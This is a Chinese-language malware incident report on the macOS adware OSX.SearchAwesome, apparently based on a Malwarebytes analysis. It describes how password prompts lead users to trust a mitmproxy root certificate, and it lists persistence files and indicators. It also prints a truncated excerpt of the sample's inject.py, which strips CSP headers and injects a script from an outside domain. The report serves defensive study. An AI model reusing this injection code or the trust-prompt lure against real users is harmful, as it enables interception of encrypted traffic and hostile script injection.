# [事件] OSX.SearchAwesome空壳磁盘映像诱导用户输入密码修改证书信任设置植入mitmproxy根证书劫持加密流量案

* **攻击类型**：高危权限诱导 / 空壳安装包诱导信任自签根证书与 HTTPS 中间人劫持（macOS 恶意广告软件）
* **活跃时间与地区**：2018 年 10 月（Malwarebytes 研究员 Adam Thomas 发现并披露） · 全球 macOS 用户 · 感染量与涉案金额原文未披露
* **涉事软件与样本**：恶意家族 `OSX.SearchAwesome`；磁盘映像卷名 `SearchpageInstaller`、内部安装应用 `spinstall`；释放应用与启动代理 `/Applications/spi.app`、`~/Library/LaunchAgents/spid.plist`、`~/Library/LaunchAgents/spid-uninstall.plist`；滥用的开源中间人组件 `mitmproxy` 及其根证书、注入脚本 `inject.py`；外部脚本加载域名与 URL `https://chaumonttechnology.com/ia/script/d.php?uid=d7a477399cd589dcfe240e9f5c3398e2&a=3675&v=a1.0.0.25`；原文未披露开发者签名或 SHA-256 哈希

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：借助种子站破解软件安装器作为二阶段载荷投递

* **行为序列与强迫交互**：
  1. `OSX.SearchAwesome` 并非独立的前端钓鱼软件，而是作为第二阶段载荷，由受害者从 BT 种子（torrent）站点下载的所谓“破解版应用（cracked app）”恶意安装器在后台下拉投递。
  2. 恶意磁盘映像 `SearchpageInstaller` 挂载后外观极其简陋，没有任何常见的背景美化图或合法软件安装向导装饰，窗口中仅包含一个名为 `spinstall` 的安装应用图标。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

![阶段 1 实景（报告原图）：SearchpageInstaller 磁盘映像仅包含单一 spinstall 图标，无任何合法安装向导装饰](../../../../assets/report_screenshots/p1_perm/www-malwarebytes-com-623e2f81ea_86bc4f9a.png)

#### 阶段 2：静默运行无界面安装器并连环触发高危系统授权弹窗

* **行为序列与强迫交互**：
  1. 当 `spinstall` 被打开后，程序不会向用户展示任何安装向导界面，而是在后台静默释放组件；由于其依托前置虚假安装器语境执行，用户唯一能感知到的交互仅是连续弹出的两个 macOS 系统密码授权框。
  2. 第一个系统授权框要求用户输入密码以批准修改系统的“证书信任设置（Certificate Trust Settings）”，实质上是将随附的 `mitmproxy` 自签名根证书写入钥匙串并设为全局受信任证书。
  3. 第二个系统授权框提示名为 `spi` 的程序正在尝试修改系统网络配置（system network configuration），要求用户再次输入密码点击允许（Modify Configuration），借此接管系统网络流量路由。
* **真实诱骗原话 / 界面文案**：

> **【macOS 系统授权弹窗 1：修改证书信任设置】**
> * `"You are making changes to your Certificate Trust Settings. Enter your password to allow this."`（“您正在更改您的证书信任设置。请输入密码以允许此操作。”）
>
> **【macOS 系统授权弹窗 2：修改系统网络配置】**
> * `"spi is trying to modify the system network configuration. Enter your password to allow this."`（“spi 正在尝试修改系统网络配置。请输入密码以允许此操作。”）

![阶段 2 实景（报告原图）：诱导用户输入密码批准修改 macOS 证书信任设置（Certificate Trust Settings）的系统弹窗](../../../../assets/report_screenshots/p1_perm/www-malwarebytes-com-623e2f81ea_00e0dd8b.png)

![阶段 2 实景（报告原图）：诱导用户输入密码允许 spi 修改系统网络配置的系统弹窗](../../../../assets/report_screenshots/p1_perm/www-malwarebytes-com-623e2f81ea_d3db691a.png)

#### 阶段 3：部署驻留代理并通过 mitmproxy 解密全机 HTTPS 流量注入恶意脚本

* **行为序列与强迫交互**：
  1. 安装器向系统写入 `/Applications/spi.app` 以及两个用户级启动代理：`~/Library/LaunchAgents/spid.plist`（用于启动 `spi.app`，若用户强制退出该应用，其在重新登录或重启前不会自动拉起）与 `~/Library/LaunchAgents/spid-uninstall.plist`（用于监控 `spi.app` 是否被删除，一旦检测到 `spi.app` 被移除即同步清理其余组件）。
  2. 借助用户授权信任的 `mitmproxy` 项目所属根证书与已篡改的网络配置，程序在本地运行开源中间人代理工具 `mitmproxy`，从而能够截获、检查并篡改原本受 HTTPS 加密保护的网页通信流量。
  3. `mitmproxy` 加载恶意自带的 `inject.py` 脚本，对所有状态码为 `200` 且响应类型为 `text/html` 的网页响应移除内容安全策略（CSP）响应头，并向页面中强制注入来自 `chaumonttechnology.com` 的外部 JavaScript 广告脚本。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

---

### 真实样本静态逆向与代码对抗特征

* **落盘应用与持久化 LaunchAgents**：
```text
/Applications/spi.app
~/Library/LaunchAgents/spid-uninstall.plist
~/Library/LaunchAgents/spid.plist
```
  * 其中 `spid-uninstall.plist` 承担反清理联动监控职责，监听 `/Applications/spi.app` 的移除事件并随之清除关联组件。
* **HTTPS 中间人剥离 CSP 与脚本注入代码（`inject.py`）**：
  * 样本利用合法开源工具 `mitmproxy` 的 `http.HTTPFlow` 响应钩子，在解码网页内容前先删去 `content-security-policy` 与 `content-security-policy-report-only` 安全头以绕过浏览器脚本执行限制，并拼接外部恶意脚本 URL：
```python
from mitmproxy import http

def response(flow: http.HTTPFlow) -> None:
    if flow.response.status_code == 200:
        if "text/html" in flow.response.headers["content-type"]:
            flow.response.headers.pop("content-security-policy", None)
            flow.response.headers.pop("content-security-policy-report-only", None)
            script_url = "https://chaumonttechnology.com/ia/script/d.php?uid=d7a477399cd589dcfe240e9f5c3398e2&a=3675&v=a1.0.0.25"
            html = flow.response.content
            html = html.decode().replace(
```

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [Mac Malware OSX.SearchAwesome Intercepts Encrypted HTTPS Traffic via mitmproxy Certificate - Malwarebytes](https://www.malwarebytes.com/blog/news/2018/10/mac-malware-intercepts-encrypted-web-traffic-for-ad-injection)
